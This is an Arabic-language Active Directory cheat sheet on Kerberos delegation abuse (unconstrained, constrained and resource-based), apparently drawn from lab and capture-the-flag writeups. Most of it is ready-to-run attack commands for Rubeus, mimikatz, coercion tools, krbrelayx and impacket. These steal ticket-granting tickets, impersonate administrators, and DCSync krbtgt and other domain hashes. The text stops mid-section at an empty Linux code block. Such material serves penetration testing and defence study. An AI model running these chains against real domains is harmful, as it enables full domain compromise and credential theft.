# 🎭 Active Directory – Kerberos Delegation Abuse

> 📝 نوتة هجمات الـ Kerberos Delegation بكل حالاتها: **Unconstrained** (انتظار أدمن، Coercion، HTTP، من Linux، وعلى **user account** بـ krbrelayx)، **Constrained** (مع وبدون Protocol Transition، `tgtdeleg`، `/altservice`، Bronze Bit)، و **RBCD** بكل الحالات: لو بتتحكم في **computer** أو **machine جديدة** أو **user عنده SPN** أو **user من غير SPN** أو **gMSA** — ولو الـ Write بتاعك على **computer / user / gMSA**.
> 📚 مبنية على مقالات: The Hacker Recipes، dirkjanm (krbrelayx)، Elad Shamir (Wagging the Dog)، James Forshaw (SPN-less RBCD)، Synacktiv، و GOAD writeup.
> ⚠️ للاستخدام في اللابات والاختبارات المصرّح بيها فقط.
> 💡 الرسومات المكتوبة `mermaid`: في Notion دوس على الـ block واختار **Preview**.

## 🔑 مفتاح OPSEC

| الرمز | المعنى |
|---|---|
| 🟢 | هادي — صعب الكشف |
| 🟡 | متوسط — ممكن يتسجّل |
| 🔴 | صاخب — بيتكشف بسهولة (MDI / SIEM) |

---

# 🧭 0. يعني إيه Delegation؟

📌 **الفكرة:** الـ Kerberos Delegation بيسمح لسيرفر إنه **يعيد استخدام credentials اليوزر** عشان يوصل لـ resources على **سيرفر تاني** باسم اليوزر. ده مهم في التطبيقات متعددة الطبقات اللي فيها **Kerberos Double Hop**: اليوزر بيدخل على **web server** (الـ hop الأول)، والـ web server بيكلّم **database server** (الـ hop التاني) **باسم اليوزر**. الهدف من الـ delegation = **انتحال اليوزر (impersonation)**.

| النوع | بيتظبط فين | علامته في AD | الـ first hop يقدر يوصل لإيه | مين يقدر يظبطه |
|---|---|---|---|---|
| **Unconstrained** | على الـ front-end | UAC `TRUSTED_FOR_DELEGATION` (524288) ← `TrustedForDelegation = True` | **أي خدمة على أي جهاز** | DA (`SeEnableDelegationPrivilege`) |
| **Constrained + Protocol Transition** | على الـ front-end | `TRUSTED_TO_AUTH_FOR_DELEGATION` (16777216) + `msDS-AllowedToDelegateTo` | الـ SPNs المحددة بس (من غير ما اليوزر يعمل Kerberos) | DA |
| **Constrained – Kerberos only** | على الـ front-end | `msDS-AllowedToDelegateTo` **من غير** الفلاج | الـ SPNs المحددة، بس لازم اليوزر يكون عمل Kerberos | DA |
| **RBCD** | على **الـ resource نفسه** | `msDS-AllowedToActOnBehalfOfOtherIdentity` (`PrincipalsAllowedToDelegateToAccount`) | الـ resource ده بس | **أي حد عنده Write على الـ resource** ⚠️ |

```powershell
# كل إعدادات الـ delegation لجهاز معيّن في أمر واحد (AD Module)
Get-ADComputer "IIS" -Properties TrustedForDelegation,TrustedToAuthForDelegation,msDS-AllowedToDelegateTo,PrincipalsAllowedToDelegateToAccount
```

---

# 1️⃣ Unconstrained Delegation

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)
[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)
[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## الفكرة

- لما الـ Unconstrained يتفعّل على حساب خدمة، الخدمة تقدر توصل **لأي خدمة على أي resource** في الدومين باسم اليوزر.
- الـ DC بيحط **TGT اليوزر جوه الـ TGS** اللي رايح للسيرفر ده (الخطوة 4). على السيرفر، الـ TGT بيتطلّع من الـ TGS ويتخزّن في **LSASS** ← السيرفر يعيد استخدامه يوصل لأي حاجة كاليوزر.
- 🔬 **تفصيلة دقيقة (dirkjanm):** الـ TGT المحوَّل مش جوه التذكرة نفسها؛ بيتبعت كـ `KRB_CRED` جوه الـ **Authenticator** بتاع الـ AP-REQ (checksum type `32771`)، متشفّر بالـ session key.
- 🎯 **الاستغلال:** لو اخترقت سيرفر Unconstrained وأي **Domain Admin** (أو **حساب الـ DC نفسه**) عمل authentication عليه ← الـ TGT بتاعه في LSASS ← تسرقه ← تبقى هو.

**المتطلبات:**
1. جهاز (أو يوزر) عليه Unconstrained Delegation.
2. **Local Admin** على الجهاز ده (عشان تقرا LSASS) — أو تحكم في **الـ user account** نفسه (شوف 1.6).
3. يوزر مميز يعمل authentication على الجهاز (بالانتظار أو بالإجبار).

## 1.1 Enumeration

```powershell
# PowerView
Get-DomainComputer -Unconstrained | select samaccountname,dnshostname
Get-DomainComputer -Unconstrained -Properties DnsHostName
Get-NetComputer -Unconstrained                                # PowerView القديمة

# AD Module
Get-ADComputer -Filter {TrustedForDelegation -eq $True}
Get-ADUser -Filter {TrustedForDelegation -eq $True}           # يوزرز عليهم Unconstrained (حالة 1.6)
# استبعد الـ DCs: primaryGroupID 515 = Domain Computers (الـ DCs = 516)
Get-ADComputer -Filter {TrustedForDelegation -eq $true -and primarygroupid -eq 515} -Properties trustedfordelegation,serviceprincipalname,description

# LDAP filter (أي أداة)
Get-ADComputer -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=524288)"
```

```text
# BloodHound (Cypher)
MATCH (c {unconstraineddelegation:true}) RETURN c
```

📌 **الشرح:**
- الـ DCs دايمًا Unconstrained افتراضيًا — **تجاهلهم**، اللي يهمك السيرفرات العادية.
- الـ `Unconstrained = TrustedForDelegation`، والـ `Constrained + protocol transition = TrustedToAuthForDelegation`.
- 💡 **الخطوة الجاية:** دوّر مين **أدمن** على الجهاز ده (`Find-LocalAdminAccess`، BloodHound `AdminTo`، أو يوزر عندك عليه WriteDACL / ACL).

🕵️ **OPSEC:** 🟢 استعلام LDAP عادي.

## 1.2 الطريقة 1: استنى أدمن (أو راقب)

```powershell
# اعرض التذاكر الموجودة في LSASS
Rubeus.exe triage
Rubeus.exe dump /user:Administrator /service:krbtgt /nowrap

# أو mimikatz: صدّر كل التذاكر واستخدم تذكرة الأدمن
SafetyKatz.exe "sekurlsa::tickets /export" "exit"
SafetyKatz.exe "kerberos::ptt C:\...\[0;2ceb8b3]-2-0-60a10000-Administrator@krbtgt-DOLLARCORP.MONEYCORP.LOCAL.kirbi" "exit"

# راقب لحد ما الأدمن يدخل (كل 5 ثواني)
Rubeus.exe monitor /interval:5 /targetuser:Administrator /nowrap
# PowerView القديمة (2.x): استنى 100 ثانية ودوّر على Administrator كل 5 ثواني
Invoke-UserHunter -ComputerName <compromised-computer> -Poll 100 -UserName Administrator -Delay 5 -Verbose
```

📌 **الشرح:** ده بطيء ومعتمد على الحظ ← عشان كده **الـ Coercion** (1.3) أحسن بكتير.

## 1.3 الطريقة 2: Coercion (إجبار الـ DC يتصل بيك) ⭐

**بروتوكولات الـ Coercion:**

| البروتوكول | الخدمة | شغالة افتراضيًا؟ | الأداة |
|---|---|---|---|
| **MS-RPRN** (Printer Bug) | Print Spooler | ✅ على Server | SpoolSample / `MS-RPRN.exe` / `printerbug.py` |
| **MS-EFSR** (PetitPotam) | EFS RPC | ✅ (حسب الـ patches) | PetitPotam / Coercer |
| **MS-WSP** | Windows Search | ❌ (افتراضي على Client OS) | WSPCoerce |
| **MS-DFSNM** | DFS Namespaces | ❌ — **MDI بيكشفه** | DFSCoerce |
| **MS-FSRVP** | File Server VSS Agent | ❌ | ShadowCoerce |
| **كلهم مع بعض** | — | — | **Coercer** (بيجرّب كل الطرق) |

[![GitHub](https://img.shields.io/badge/GitHub-leechristensen%2FSpoolSample-181717?logo=github)](https://github.com/leechristensen/SpoolSample)
[![GitHub](https://img.shields.io/badge/GitHub-p0dalirius%2FCoercer-181717?logo=github)](https://github.com/p0dalirius/Coercer)
[![GitHub](https://img.shields.io/badge/GitHub-topotam%2FPetitPotam-181717?logo=github)](https://github.com/topotam/PetitPotam)

```powershell
# 1) على السيرفر الـ Unconstrained (أدمن): Rubeus بيراقب TGTs جديدة للـ DC
Rubeus.exe monitor /interval:5 /targetuser:DCORP-DC$ /nowrap

# 2) من أي جهاز كـ domain user: أجبر الـ DC يتصل بالسيرفر
MS-RPRN.exe \\dcorp-dc.dollarcorp.moneycorp.local \\dcorp-appsrv.dollarcorp.moneycorp.local
SpoolSample.exe PDC IIS
WSPCoerce.exe DCORP-DC DCORP-APPSRV
DFSCoerce.exe -t dcorp-dc -l dcorp-appsrv
```

```bash
# من Linux: Coercer بيجرّب كل البروتوكولات (MS-RPRN, MS-EFSR, MS-DFSNM...)
coercer coerce -u <user> -d north.sevenkingdoms.local -p '<password>' -t kingslanding.sevenkingdoms.local -l winterfell --always-continue
```

![SpoolSample](images/deleg-spoolsample.png)
*`SpoolSample.exe pdc iis` — مفيش output مفيد، بس الـ authentication بيحصل في الخلفية.*

![Rubeus monitor – TGT الـ DC وصل](images/deleg-rubeus-monitor-dc.png)
*`Rubeus monitor` على `winterfell` مسك **TGT `KINGSLANDING$`** (الـ DC). لاحظ الـ Flags: **`forwarded, forwardable`** = ده TGT محوَّل بالـ delegation.*

```powershell
# 3) استخدم TGT الـ DC$ (elevated) واعمل DCSync
Rubeus.exe ptt /ticket:<base64 TGT of DC$>
# أو احفظه كـ .kirbi
[IO.File]::WriteAllBytes("C:\PDC.kirbi", [Convert]::FromBase64String("<base64>"))
mimikatz.exe "privilege::debug" "kerberos::ptt PDC.kirbi" "lsadump::dcsync /domain:wargrey.mon /user:Administrator" "exit"
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"
```

![Rubeus monitor – TGT الـ PDC$](images/deleg-rubeus-monitor-pdc.png)
*نفس الحركة في lab تاني: TGT **`PDC$@WARGREY.MON`** وصل بعد `SpoolSample.exe PDC IIS`.*

📌 **الشرح:**
- الـ TGT بتاع **حساب الـ DC** (`DC$`) مش بيدّيك shell على الـ DC، بس حسابات الـ DCs عندها **صلاحيات Replication** ← **DCSync** مباشرة.
- `RpcRemoteFindFirstPrinterChangeNotificationEx failed. Error Code 1722` = **طبيعي**.
- لازم traffic على **445** من جهازك للـ DC، ومن الـ DC للسيرفر بتاعك.

> 🧪 **سيناريو من GOAD (writeup: mayfly – GOADv2 part 10): من child لـ parent**
> 1. `winterfell` (DC الـ child `north.sevenkingdoms.local`) عليه Unconstrained (كل DC كده)، وإحنا عندنا session كـ `eddard.stark` (أدمن) عليه.
> 2. على `winterfell`: `Rubeus.exe monitor /monitorinterval:10 /targetuser:kingslanding$ /nowrap`.
> 3. من Linux كـ `arya.stark` (أي domain user): `coercer coerce ... -t kingslanding.sevenkingdoms.local -l winterfell`.
> 4. وصل **TGT `KINGSLANDING$`** (DC الـ parent) ← حوّلناه لـ ccache ← `secretsdump.py -k` على الـ **parent domain** 👑 (شوف 1.5).

🕵️ **OPSEC:** 🔴 MS-DFSNM بيتكشف بـ MDI. TGT لحساب DC بيتستخدم من جهاز تاني + DCSync = alerts. MS-RPRN شغال بس لو الـ Spooler شغال على الـ DC.

## 1.4 الطريقة 3: HTTP Authentication (خلّي الأدمن يفتح موقعك)

📌 **الفكرة:** لو السيرفر الـ Unconstrained عليه **IIS / web app** بـ Windows Authentication، أي يوزر يفتح الموقع بيبعت **TGT بتاعه** مع الـ TGS. لو الأدمن فتحه (أو قدرت تشغّل أمر في context بتاعه) ← الـ TGT عندك.

```powershell
# في context الأدمن (أو أي يوزر عايز تسرق TGT بتاعه)
Invoke-WebRequest http://iis.wargrey.mon -UseDefaultCredentials -UseBasicParsing
```

![الأدمن بيعمل authentication على IIS](images/deleg-http-auth-prompt.png)
*الأدمن بيفتح `iis.wargrey.mon` من المتصفح ← Windows Authentication ← الـ TGT بتاعه اتبعت للسيرفر الـ Unconstrained.*

```powershell
# على السيرفر: صدّر التذاكر واستخدم TGT الأدمن
.\mimikatz.exe "privilege::debug" "sekurlsa::tickets /export" "exit"
.\mimikatz.exe "privilege::debug" "kerberos::ptt [0;14239a]-2-0-60a10000-Administrator@krbtgt-WARGREY.MON.kirbi" "exit"
klist
dir \\pdc\c$
.\PsExec64.exe \\pdc cmd
```

![kerberos::ptt بتذكرة الأدمن](images/deleg-mimikatz-ptt.png)
*`kerberos::ptt` بملف الـ `.kirbi` بتاع **Administrator@krbtgt-WARGREY.MON** ← `OK`.*

![klist و dir على الـ DC](images/deleg-klist-dir.png)
*`klist` بيوضح **TGT لـ Administrator** بالـ flags `forwardable forwarded` ← `dir \\pdc\c$` شغال = **Domain Admin**.*

## 1.5 من Linux: تحويل التذكرة واستخدامها

[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)

```bash
# الـ base64 من Rubeus (شيل المسافات والسطور الجديدة) ← kirbi ← ccache
cat b64.txt | base64 -d > ticket.kirbi
ticketConverter.py ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
# DCSync بتذكرة الـ DC$
secretsdump.py -k -no-pass SEVENKINGDOMS.LOCAL/'KINGSLANDING$'@KINGSLANDING
secretsdump.py -k -no-pass -just-dc dc.domain.local
```

📌 **الشرح:** Rubeus/mimikatz بيستخدموا **`.kirbi`**، و impacket بيستخدم **`.ccache`** — `ticketConverter.py` بيحوّل في الاتجاهين.

## 1.6 Unconstrained على **User Account** (krbrelayx)

[![GitHub](https://img.shields.io/badge/GitHub-dirkjanm%2Fkrbrelayx-181717?logo=github)](https://github.com/dirkjanm/krbrelayx)

📌 **الفكرة:** لو الـ Unconstrained مش على جهاز، على **يوزر خدمة** (زي `sqlserv`) — مفيش جهاز تشغّل عليه Rubeus. الحل: تخلّي **جهازك إنت** "يبقى" الخدمة دي: تضيف **SPN** لليوزر بيشاور على hostname بتاعك، وتعمل **DNS record** للـ hostname ده بالـ IP بتاعك، وتشغّل **krbrelayx** بمفتاح اليوزر عشان يفك التذاكر ويطلّع الـ TGT.

![Unconstrained على user account – krbrelayx](images/diag-unconstrained-user.png)
*(1) `addspn.py` يضيف `HOST/attacker...` لليوزر ← (2) `dnstool.py` يعمل A record بالـ IP بتاعك ← (3) krbrelayx بمفتاح اليوزر ← (4) Coercion للـ DC ← (5) الـ DC بيبعت AP-REQ فيه الـ TGT المحوَّل ← (6) krbrelayx بيفكه ويحفظ **TGT الـ DC$** ← (7) DCSync.*

**المتطلبات:** باسورد (أو NT hash) اليوزر اللي عليه Unconstrained، + صلاحية **كتابة الـ SPN** بتاعه (ده نفسه، أو Account Operators، أو OU delegation)، + إن أي domain user يقدر يضيف DNS records (الافتراضي).

```bash
# 1) SPN على اليوزر بيشاور على hostname بتاعك
addspn.py -u 'DOMAIN\user' -p '<password>' -t sqlserv -s HOST/attacker.domain.local dc.domain.local
# 2) DNS record للـ hostname ده (استنى ~3 دقايق لحد ما يتحل)
dnstool.py -u 'DOMAIN\user' -p '<password>' -r attacker.domain.local -d <attacker_IP> --action add dc.domain.local
nslookup attacker.domain.local
# 3) شغّل krbrelayx بمفتاح اليوزر (salt = REALM + sAMAccountName بحروفه)
krbrelayx.py --krbsalt DOMAIN.LOCALsqlserv --krbpass '<password>'
#   أو: krbrelayx.py -hashes :<NThash>     |   krbrelayx.py -aesKey <AES256>
# 4) أجبر الـ DC يتصل بـ attacker.domain.local
printerbug.py 'domain.local/user:<password>'@dc.domain.local attacker.domain.local
# 5) الـ TGT اتحفظ كـ ccache ← DCSync
export KRB5CCNAME='DC$@DOMAIN.LOCAL_krbtgt@DOMAIN.LOCAL.ccache'
secretsdump.py -k -no-pass -just-dc dc.domain.local
```

📌 **الشرح:**
- **الـ salt:** لليوزر = `REALM` + الـ `sAMAccountName` (case-sensitive)، ولحساب جهاز = `REALM` + `host` + الـ FQDN بالـ lowercase. تذاكر اليوزرز غالبًا RC4 (NT hash)، والأجهزة AES256.
- لو الـ Unconstrained على **جهاز** إنت مش أدمن عليه بس معاك مفتاحه: `addspn.py` العادي بيفشل (الـ Validated write بيسمح بـ SPNs بتطابق الـ hostname بس) ← استخدم **`--additional`** (بيكتب في `msDS-AdditionalDnsHostName`).
- krbrelayx يقدر كمان يعمل **relay** للـ LDAP (`-t ldap://dc --escalate-user <user>`) بدل ما يحفظ التذكرة.

> 🧪 **سيناريو (dirkjanm – Relaying Kerberos):** يوزر `helpdesk` عنده صلاحيات على OU فيها حساب الخدمة **`sqlserv`** (عليه Unconstrained) ← `addspn.py -t sqlserv -s http/evil.internal.corp` + `dnstool.py -r evil.internal.corp` ← `krbrelayx.py --krbsalt INTERNAL.CORPsqlserv --krbpass <password>` ← Coercion للـ DC ← **TGT الـ DC** ← DCSync.

🕵️ **OPSEC:** 🟡 / 🔴 تعديل SPN (Event 5136) + DNS record جديد + coercion — كله بيتسجّل.

---

# 2️⃣ Constrained Delegation

## الفكرة

- بيسمح للـ first hop يوصل **لخدمات محددة بس** على **أجهزة محددة** باسم اليوزر (قائمة SPNs في **`msDS-AllowedToDelegateTo`**).
- **Protocol Transition** (`TRUSTED_TO_AUTH_FOR_DELEGATION` = "Use any authentication protocol"): لما اليوزر يدخل **من غير Kerberos** (NTLM / forms...)، الخدمة لسه تقدر تحوّل الطلب لـ Kerberos.
- الانتحال بيتم بامتداد **S4U (Service for User)**:
  - **S4U2Self:** الخدمة بتاخد **TGS لنفسها** باسم أي يوزر — **باسمه بس، من غير باسورده**. التذكرة دي **forwardable** بس لو الفلاج `TRUSTED_TO_AUTH_FOR_DELEGATION` موجود.
  - **S4U2Proxy:** الخدمة بتقدّم التذكرة دي وتاخد **TGS لخدمة تانية** باسم اليوزر — الخدمات المسموحة = اللي في `msDS-AllowedToDelegateTo`.

🎯 **الاستغلال:** لو معاك **حساب الخدمة** (باسورده أو الـ hash أو الـ AES، أو حتى **code execution** بيه)، تقدر توصل للخدمات اللي في `msDS-AllowedToDelegateTo` **كأي يوزر** (حتى Domain Admin).

## 2.1 Enumeration

```powershell
# PowerView – يوزرز وأجهزة عليهم Constrained
Get-DomainUser -TrustedToAuth | select samaccountname,msds-allowedtodelegateto,useraccountcontrol
Get-DomainComputer -TrustedToAuth | select samaccountname,msds-allowedtodelegateto,useraccountcontrol

# AD Module (بيجيب الاتنين: مع وبدون protocol transition)
Get-ADObject -Filter {msDS-AllowedToDelegateTo -ne "$null"} -Properties msDS-AllowedToDelegateTo,TrustedToAuthForDelegation
```

🕵️ **OPSEC:** 🟢 LDAP عادي.

## 2.2 مع Protocol Transition — معاك الـ hash / AES

```powershell
# TGT + S4U2Self + S4U2Proxy في أمر واحد
Rubeus.exe s4u /user:websvc /aes256:<AES256> /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.LOCAL" /ptt

# أو على خطوتين: TGT الأول، وبعدين s4u بيه
Rubeus.exe asktgt /user:websvc /domain:dollarcorp.moneycorp.local /aes256:<AES256> /nowrap
Rubeus.exe s4u /ticket:<base64 TGT> /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.LOCAL" /ptt

klist
dir \\dcorp-mssql.dollarcorp.moneycorp.local\c$
```

```bash
# Linux (impacket)
getST.py -spn 'CIFS/winterfell' -impersonate Administrator -dc-ip <DC_IP> 'north.sevenkingdoms.local/jon.snow:<password>'
export KRB5CCNAME=Administrator@CIFS_winterfell@NORTH.SEVENKINGDOMS.LOCAL.ccache
smbclient.py -k -no-pass north.sevenkingdoms.local/Administrator@winterfell
```

## 2.3 مع Protocol Transition — **مفيش** hash (بس code execution كحساب الخدمة)

📌 **الفكرة:** لو إنت شغّال **كـ** حساب الخدمة (مثلًا shell من الـ web app اللي شغال بيه) ومعاكش باسورده، **`tgtdeleg`** بيستغل GSS-API ويطلّعلك **TGT صالح (بالـ session key)** لليوزر الحالي **من غير elevation** — وبعدين `s4u` بيه.

```powershell
Rubeus.exe tgtdeleg /nowrap
Rubeus.exe s4u /ticket:<TGT from tgtdeleg> /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.LOCAL" /ptt
```

> 🔗 **`tgtdeleg` فشل؟** غالبًا بسبب Credential Guard. السبب والبدائل في [AD-Credential-Dumping](AD-Credential-Dumping.md) قسم 3️⃣.

## 2.4 الحيلة الكبيرة: `/altservice` (الـ SPN مش متشفّر)

📌 **الفكرة:** اسم الخدمة (`sname`) جوه الـ TGS **برّه الجزء المتشفّر** ← تقدر تطلب تذكرة لخدمة مسموحة (زي `TIME`) وتغيّر اسمها لأي خدمة تانية **على نفس الجهاز** (كلهم متشفرين بنفس مفتاح حساب الجهاز).

| الخدمة (SPN) | بتديك إيه |
|---|---|
| **CIFS** | الـ file shares (`dir \\host\c$`)، ومع **HOST** ← PsExec |
| **HOST** | Scheduled Tasks، PsExec (مع CIFS)، WMI (مع **RPCSS**) |
| **HTTP** | **WinRM / PowerShell Remoting** (`winrs`, `Enter-PSSession`) |
| **LDAP** | على DC ← **DCSync** 👑 |
| **MSSQLSvc** | **sysadmin** على الـ SQL Server |
| **RPCSS** | WMI (مع HOST) |

```powershell
# الـ delegation لـ TIME على الـ DC ← نغيّرها لـ LDAP ← DCSync
Rubeus.exe s4u /user:dcorp-adminsrv$ /aes256:<AES256> /impersonateuser:Administrator /msdsspn:time/dcorp-dc.dollarcorp.moneycorp.LOCAL /altservice:ldap /ptt
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"

# أكتر من خدمة مرة واحدة
Rubeus.exe s4u /ticket:<ticket> /impersonateuser:Administrator /msdsspn:cifs/pdc /altservice:HTTP,HOST,CIFS /domain:wargrey.mon /dc:pdc.wargrey.mon /ptt
```

💡 **انتحل حساب الـ DC نفسه للـ DCSync:** لو الـ Administrator في **Protected Users** أو "sensitive" (الـ S4U هيفشل)، انتحل **حساب جهاز الـ DC** (`DC$`) — حسابات الأجهزة نادرًا ما تكون محمية، وعندها صلاحيات Replication:

```powershell
Rubeus.exe s4u /user:jon.snow /aes256:<AES256> /impersonateuser:winterfell$ /msdsspn:CIFS/winterfell.north.sevenkingdoms.local /altservice:ldap /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
SafetyKatz.exe "lsadump::dcsync /user:north\krbtgt" "exit"
```

> 🧪 **سيناريو من GOAD: `jon.snow` ← `CIFS/winterfell`**
> `jon.snow` عليه Constrained **مع protocol transition** لـ `CIFS/winterfell` (DC الـ north) ← `Rubeus asktgt /user:jon.snow /rc4:<hash>` ← `s4u /impersonateuser:administrator /msdsspn:CIFS/winterfell /ptt` ← أو بـ `/impersonateuser:winterfell$ /altservice:ldap` ← DCSync لـ `north.sevenkingdoms.local`.

## 2.5 من غير Protocol Transition ("Kerberos only") — حيلة RBCD

📌 **المشكلة:** من غير `TRUSTED_TO_AUTH_FOR_DELEGATION`، تذكرة الـ **S4U2Self** بتاعة الخدمة **مش forwardable** ← الـ S4U2Proxy بيرفضها (`KDC_ERR_BADOPTION`) ← `Rubeus s4u` العادي **بيفشل**.

📌 **الحل (Elad Shamir – Wagging the Dog):** مخرجات **RBCD** دايمًا **forwardable** (حتى لو تذكرة الـ S4U2Self مكانتش). فبنعمل RBCD **على حساب الخدمة نفسه** (SVC_B) من حساب إحنا متحكمين فيه (FAKE$) ← ناخد تذكرة forwardable لـ SVC_B ← نستخدمها كـ **additional ticket** في الـ S4U2Proxy العادي بتاع SVC_B.

![Constrained Kerberos-only – حيلة RBCD](images/diag-constrained-kerbonly.png)
*(1) RBCD على SVC_B يسمح لـ FAKE$ ← (2-3) FAKE$ بياخد **TGS forwardable** لـ Administrator على SVC_B ← (4) SVC_B بيعمل S4U2Proxy بالتذكرة دي للهدف في `msDS-AllowedToDelegateTo` ← (5-6) تذكرة Administrator للهدف + `altservice`.*

**المتطلبات:** مفاتيح **SVC_B** (حساب الـ Constrained) + **Write** على SVC_B (عشان تعمل RBCD عليه) + حساب تاني بـ SPN أو `$` (FAKE$).

```bash
# GOAD: castelblack$ عليه Constrained (Kerberos only) لـ HTTP/winterfell
addcomputer.py -computer-name 'rbcd_const$' -computer-pass '<pass>' -dc-ip <DC_IP> 'north.sevenkingdoms.local/<user>:<password>'
rbcd.py -delegate-from 'rbcd_const$' -delegate-to 'castelblack$' -dc-ip <DC_IP> -action write 'north.sevenkingdoms.local/<user>:<password>'
# (1) FAKE$ → تذكرة forwardable لـ administrator على castelblack
getST.py -spn 'host/castelblack' -impersonate administrator -dc-ip <DC_IP> 'north.sevenkingdoms.local/rbcd_const$:<pass>'
# (2) castelblack$ → S4U2Proxy بالتذكرة دي كـ additional ticket + altservice
getST.py -spn 'http/winterfell' -impersonate administrator -altservice 'cifs/winterfell' -additional-ticket administrator@host_castelblack@NORTH.SEVENKINGDOMS.LOCAL.ccache -hashes :<castelblack$ NT> -dc-ip <DC_IP> 'north.sevenkingdoms.local/castelblack$'
export KRB5CCNAME=administrator@cifs_winterfell@NORTH.SEVENKINGDOMS.LOCAL.ccache
wmiexec.py -k -no-pass north.sevenkingdoms.local/administrator@winterfell
```

```powershell
# نفس الفكرة بـ Rubeus: /tgs بيدّي التذكرة الـ forwardable للـ S4U2Proxy
Rubeus.exe s4u /user:rbcd_const$ /rc4:<hash> /impersonateuser:administrator /msdsspn:host/castelblack /nowrap
Rubeus.exe s4u /user:castelblack$ /aes256:<AES256> /tgs:<ticket from previous step> /msdsspn:http/winterfell /altservice:cifs /ptt
```

⚠️ **ملاحظات:**
- النسخة "**self-RBCD**" (إن SVC_B يعمل RBCD لنفسه، لأن حسابات الأجهزة تقدر تكتب الـ attribute بتاعها) **اتقفلت** من مايكروسوفت تقريبًا أغسطس/سبتمبر 2022 — لازم حساب **تاني** (FAKE$).
- الـ Constrained الكلاسيكي ليه أولوية على RBCD **على نفس الحساب**.

## 2.6 Bronze Bit (CVE-2020-17049) — للمعرفة

📌 **الفكرة:** الفلاج **Forwardable** جوه تذكرة الـ S4U2Self متشفّر بمفتاح الخدمة **بس مش متغطّي بتوقيع الـ PAC** ← لو معاك **المفتاح الأصلي** للخدمة، تفك التذكرة، تقلب الفلاج لـ 1، وتشفّرها تاني ← بتعدّي **Kerberos-only** و **Protected Users / sensitive**.

```powershell
Rubeus.exe s4u /user:svc /aes256:<AES256> /impersonateuser:Administrator /msdsspn:cifs/target /bronzebit /ptt
```
```bash
getST.py -spn cifs/target -impersonate Administrator -force-forwardable -hashes :<NT> 'domain/svc'
```

⚠️ **اتقفل** في تحديثات نوفمبر/ديسمبر 2020 (KB4598347، توقيع جديد للتذكرة في MS-PAC) — بيشتغل بس على DCs قديمة مش متحدّثة.

## 2.7 S4U2Self لنفسك وعبر الدومينات (للمعرفة)

- **`/self`:** لو معاك مفاتيح **حساب جهاز**، S4U2Self لوحدها بتدّيك تذكرة لأي يوزر (حتى لو Protected Users) **للجهاز ده نفسه** ← مع `/altservice:host/<machine>` أو `cifs/<machine>` تبقى **أدمن على الجهاز** (مفيد بعد Shadow Credentials على جهاز).
- **S4U2Self referral عبر الدومينات:** بالـ trust key بس، Rubeus بيعتبر التذكرة المدّية `/ticket` كـ referral:

```powershell
Rubeus.exe s4u /self /targetdomain:internal.zeroday.lab /dc:idc1.internal.zeroday.lab /impersonateuser:external.admin /domain:external.zeroday.lab /altservice:host/isql1.internal.zeroday.lab /nowrap /ticket:C:\temp\s4u2self-referral.kirbi
```

🕵️ **OPSEC (Constrained كله):** 🟡 الـ S4U بيتسجّل كـ **4769** (S4U2Self: الحساب = الخدمة، S4U2Proxy: حقل Transited Services مش فاضي). MDI بيراقب الـ S4U الغريب. DCSync بعدها 🔴.

---

# 3️⃣ Resource-Based Constrained Delegation (RBCD)

## الفكرة

- **في Unconstrained و Constrained:** الـ front-end **بيتقاله** يقدر يعمل delegation لإيه.
- **في RBCD:** الـ resource (الجهاز) **بيحدد هو** بيثق في مين.
- RBCD زي Constrained في الفكرة، بس **التنفيذ مختلف** — والأهم إنه محتاج **Write** بس، مش DA.
- مفيش GUI ليه في ADUC — بيتظبط بـ PowerShell / LDAP بس.

![RBCD – التدفّق العام](images/diag-rbcd-flow.png)
*(1) بتكتب SID حساب إنت متحكم فيه (SVC$) في `msDS-AllowedToActOnBehalfOfOtherIdentity` بتاع الهدف ← (2-3) TGT لـ SVC$ ← (4-5) **S4U2Self** كـ Administrator ← (6) **S4U2Proxy** والـ KDC بيتأكد إن SVC$ في الـ attribute ← (7) TGS لـ Administrator على الهدف ← (8) Pass-the-Ticket.*

**🎯 المتطلبات (حاجتين بس):**
1. **Write** على الـ object المستهدف: `GenericWrite` أو `GenericAll` أو `WriteProperty` (على الـ attribute ده أو كل الـ attributes) أو `WriteDACL` / `Owner` (تدّي نفسك الصلاحية الأول).
2. **مفتاح Kerberos لحساب واحد** ينفع يكون الـ delegating principal (SVC$) — شوف **الحالات A-E** تحت.
- الـ DC لازم يكون **Server 2012** أو أحدث.

## 3.1 Enumeration

```powershell
# كل الأجهزة اللي اليوزر الحالي عنده صلاحيات عليها (PowerView)
Get-DomainComputer | Get-ObjectAcl -ResolveGUIDs | Foreach-Object {$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier.value) -Force; $_} | Foreach-Object {if ($_.Identity -eq $("$env:UserDomain\$env:Username")) {$_}}

# أو ليوزر معيّن إنت متحكم فيه
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match 'ciadmin'}

# الأجهزة اللي عليها RBCD مظبوط حاليًا
Get-DomainComputer -Properties DNSHostName,msDS-AllowedToActOnBehalfOfOtherIdentity | ?{$_.'msDS-AllowedToActOnBehalfOfOtherIdentity' -ne $null}
Get-DomainRBCD                                                                    # PowerView dev
Get-ADComputer -Filter * -Properties PrincipalsAllowedToDelegateToAccount | ?{$_.PrincipalsAllowedToDelegateToAccount}

# الـ MachineAccountQuota (كام جهاز يقدر أي يوزر يضيف – الافتراضي 10)
Get-ADObject (Get-ADDomain).DistinguishedName -Properties ms-DS-MachineAccountQuota
```

```bash
# Linux
